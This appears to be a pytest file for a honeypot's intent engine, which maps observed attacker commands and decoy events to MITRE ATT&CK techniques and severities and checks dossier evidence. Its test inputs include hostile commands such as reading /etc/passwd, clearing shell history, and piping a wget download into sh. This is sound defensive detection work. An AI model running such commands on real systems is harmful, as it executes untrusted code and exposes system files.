"""Intent engine: command classification, event tagging and dossier evidence validation."""
import intent


def test_classify_command_maps_common_attacker_commands():
    assert intent.classify_command("cat /etc/passwd") == ["T1087.001"]
    assert intent.classify_command("whoami") == ["T1033"]
    assert intent.classify_command("crontab -e") == ["T1053.003"]
    assert intent.classify_command("history -c") == ["T1070.003"]


def test_classify_command_splits_pipelines():
    assert intent.classify_command("wget http://x/a.sh | sh") == ["T1105", "T1059.004"]


def test_classify_command_unknown_is_empty():
    assert intent.classify_command("definitely-not-a-command --flag") == []


def test_every_technique_id_is_in_the_catalogue():
    for _, tids in intent.CMD_RULES:
        for tid in tids:
            assert tid in intent.TECHNIQUES
            assert intent.TECHNIQUES[tid][1] in intent.TACTICS


def test_tag_failed_login_is_brute_force():
    sev, summary, techs = intent.tag("auth_fail", "web", {"username": "admin", "password": "x"})
    assert sev == "medium"
    assert [t["id"] for t in techs] == ["T1110.001"]
    assert "admin" in summary


def test_tag_successful_ssh_login_is_high_with_remote_services():
    sev, _, techs = intent.tag("auth_success", "ssh", {"username": "deploy"})
    assert sev == "high"
    assert {t["id"] for t in techs} == {"T1078", "T1021.004"}


def test_tag_bait_download_is_critical_collection_and_exfil():
    sev, summary, techs = intent.tag("download", "web", {"filename": "x.sql", "token": "abc"})
    assert sev == "critical"
    assert {t["id"] for t in techs} == {"T1005", "T1041"}
    assert "x.sql" in summary


def test_tag_canary_is_critical():
    sev, _, _ = intent.tag("canary_dns", "canary", {"filename": "x", "opener_ip": "1.2.3.4"})
    assert sev == "critical"


def test_tag_recon_path_is_low():
    sev, _, techs = intent.tag("http_request", "web", {"path": "/.env", "method": "GET", "status": 200})
    assert sev == "low"
    assert techs[0]["id"] == "T1595.003"


def test_validate_drops_claims_without_real_evidence_and_clamps_confidence():
    events = [{"id": 1}, {"id": 2}]
    d = {"confidence": 7, "techniques": [
        {"id": "T1033", "evidence_event_ids": [1, 99]},
        {"id": "T1005", "evidence_event_ids": [42]},
    ]}
    out, dropped = intent.validate(d, events)
    assert dropped == 1
    assert [t["id"] for t in out["techniques"]] == ["T1033"]
    assert out["techniques"][0]["evidence_event_ids"] == [1]
    assert out["confidence"] == 1.0


def test_rule_dossier_only_cites_recorded_events():
    session = {"id": "S-ABC123", "src_ip": "203.0.113.5", "first_seen": 0, "last_seen": 10, "decoys": ["ssh"],
               "techniques": [], "event_count": 2, "max_severity": "medium", "status": "active", "fingerprints": []}
    events = [
        {"id": 1, "ts": 1, "kind": "command", "decoy": "ssh", "severity": "low", "summary": "$ whoami",
         "payload": {"cmd": "whoami"}, "techniques": [intent.tech("T1033")], "src_ip": "203.0.113.5"},
        {"id": 2, "ts": 2, "kind": "command", "decoy": "ssh", "severity": "medium", "summary": "$ cat /etc/passwd",
         "payload": {"cmd": "cat /etc/passwd"}, "techniques": [intent.tech("T1087.001")], "src_ip": "203.0.113.5"},
    ]
    d, dropped = intent.validate(intent.rule_dossier(session, events), events)
    assert dropped == 0
    cited = {i for t in d["techniques"] for i in t["evidence_event_ids"]}
    assert cited <= {1, 2}
    assert 0.0 <= d["confidence"] <= 1.0
